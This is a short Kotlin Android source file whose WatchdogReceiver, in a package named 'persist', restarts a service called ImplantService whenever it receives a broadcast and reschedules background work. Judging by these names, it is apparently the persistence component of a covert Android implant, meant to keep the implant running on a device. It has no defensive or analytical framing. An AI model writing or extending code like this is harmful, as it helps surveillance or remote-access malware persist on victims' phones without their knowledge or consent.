package com.platform.client.persist

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build
import com.platform.client.ImplantService

class WatchdogReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        val i = Intent(ctx, ImplantService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            ctx.startForegroundService(i)
        } else {
            ctx.startService(i)
        }
        WorkScheduler.schedule(ctx)
    }
}
